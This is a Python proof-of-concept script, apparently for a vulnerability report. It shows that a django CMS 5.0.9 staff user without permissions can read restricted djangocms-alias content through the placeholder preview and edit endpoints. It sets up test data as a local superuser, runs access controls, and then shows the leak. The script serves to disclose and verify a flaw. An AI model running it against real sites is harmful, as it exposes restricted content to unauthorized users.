"""django CMS 5.0.9: a staff user with no permissions can read any djangocms-alias content through the
object preview/edit endpoints, though the alias admin and the (fixed in 5.0.9) structure endpoint deny it.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, secrets, urllib.request, urllib.parse, urllib.error, http.cookiejar

B = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:8000'
ADMIN, ADMIN_PW = 'siteadmin', 'Local-test-only-0001!'   # used only to set up test data
TAG = secrets.token_hex(4)
MARK = 'ALIAS-SECRET-' + secrets.token_hex(8)

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

class Client:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
    def tok(self):
        return next(c.value for c in self.cj if c.name == 'csrftoken')
    def get(self, p):
        try:
            r = self.op.open(B + p); return r.status, r.read().decode(errors='replace'), r.geturl()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(errors='replace'), B + p
    def post(self, p, data):
        data = dict(data); data['csrfmiddlewaretoken'] = self.tok()
        req = urllib.request.Request(B + p, data=urllib.parse.urlencode(data, doseq=True).encode(),
                                     headers={'Referer': B + p})
        try:
            r = self.op.open(req); return r.status, r.read().decode(errors='replace'), r.geturl()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(errors='replace'), B + p
    def login(self, u, pw):
        self.get('/en/admin/login/')
        self.post('/en/admin/login/?next=/en/admin/', {'username': u, 'password': pw, 'next': '/en/admin/'})
        s, b, url = self.get('/en/admin/')
        if s != 200 or '/login/' in url:
            fail('login failed for ' + u)
        return self

# ---- setup (as superuser, only to create data) ----
adm = Client().login(ADMIN, ADMIN_PW)
# 1. a staff user with no permissions at all
user, pw = 'nobody_' + TAG, 'Np-' + secrets.token_hex(10) + '!'
s, b, url = adm.post('/en/admin/auth/user/add/', {'username': user, 'usable_password': 'true',
                                                  'password1': pw, 'password2': pw, '_continue': '1'})
m = re.search(r'/auth/user/(\d+)/change/', url)
if not m: fail('could not create user')
uid = m.group(1)
s, b, _ = adm.get(f'/en/admin/auth/user/{uid}/change/')
def val(name):
    mm = re.search(r'name="%s"[^>]*value="([^"]*)"' % name, b) or re.search(r'value="([^"]*)"[^>]*name="%s"' % name, b)
    return mm.group(1) if mm else ''
s, b2, url = adm.post(f'/en/admin/auth/user/{uid}/change/', {
    'username': user, 'first_name': '', 'last_name': '', 'email': '', 'is_active': 'on', 'is_staff': 'on',
    'last_login_0': '', 'last_login_1': '',
    'date_joined_0': val('date_joined_0'), 'date_joined_1': val('date_joined_1'),
    'initial-date_joined_0': val('date_joined_0'), 'initial-date_joined_1': val('date_joined_1'),
    '_save': 'Save'})
if '/change/' in url and 'errornote' in b2: fail('could not make user staff')
# 2. a category and an alias holding a secret note
s, b, url = adm.post('/en/admin/djangocms_alias/category/add/?language=en', {'name': 'Cat ' + TAG, '_continue': '1'})
m = re.search(r'/category/(\d+)/change/', url)
if not m: fail('could not create category')
cat = m.group(1)
s, b, url = adm.post('/en/admin/djangocms_alias/alias/add/?language=en', {
    'content__name': 'Restricted ' + TAG, 'category': cat, 'site': '', 'content__language': 'en',
    'initial-content__language': 'en', '_save': '1'})
s, b, _ = adm.get('/en/admin/djangocms_alias/alias/?language=en&category=' + cat)
m = re.search(r'/admin/cms/placeholder/object/(\d+)/preview/(\d+)/', b)
if not m: fail('could not find alias preview link')
ct, pk = m.groups()
s, b, _ = adm.get(f'/en/admin/cms/placeholder/object/{ct}/structure/{pk}/')
m = re.search(r'cms-placeholder-(\d+)', b) or re.search(r'placeholder_id["\']?\s*[:=]\s*["\']?(\d+)', b)
if not m: fail('could not find alias placeholder id')
ph = m.group(1)
q = urllib.parse.urlencode({'placeholder_id': ph, 'plugin_type': 'NotePlugin', 'plugin_language': 'en', 'plugin_position': 1})
s, b, _ = adm.post('/en/admin/cms/placeholder/add-plugin/?' + q, {'body': MARK, '_save': 'Save'})
s, b, _ = adm.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{pk}/')
if MARK not in b: fail('setup: secret note not in alias as superuser')
print(f'setup: staff user {user} (no permissions), alias content ct={ct} pk={pk}, placeholder {ph}')

# ---- control: the permission rules deny this user the alias ----
low = Client().login(user, pw)
s1, b1, _ = low.get('/en/admin/djangocms_alias/alias/')
s2, b2, _ = low.get(f'/en/admin/cms/placeholder/object/{ct}/structure/{pk}/')
print(f'control: alias admin changelist -> {s1}; structure endpoint (5.0.9 fix) -> {s2}; secret shown: {MARK in b1 or MARK in b2}')
if s1 != 403 or s2 != 404 or MARK in b1 or MARK in b2:
    fail('control did not hold')
anon = Client()
s4, b4, u4 = anon.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{pk}/')
print(f'control: anonymous preview -> {s4} {u4.replace(B, "")}; secret shown: {MARK in b4}')
if MARK in b4: fail('anonymous sees it too (unexpected)')

# ---- gap: preview/edit endpoints render the alias for the same user ----
ok = False
for ep in ('preview', 'edit'):
    s, b, _ = low.get(f'/en/admin/cms/placeholder/object/{ct}/{ep}/{pk}/')
    seen = MARK in b
    print(f'gap: /admin/cms/placeholder/object/{ct}/{ep}/{pk}/ as {user} -> {s}; secret shown: {seen}')
    ok = ok or seen
if ok:
    print('PROOF: OK'); sys.exit(0)
fail('gap not shown')
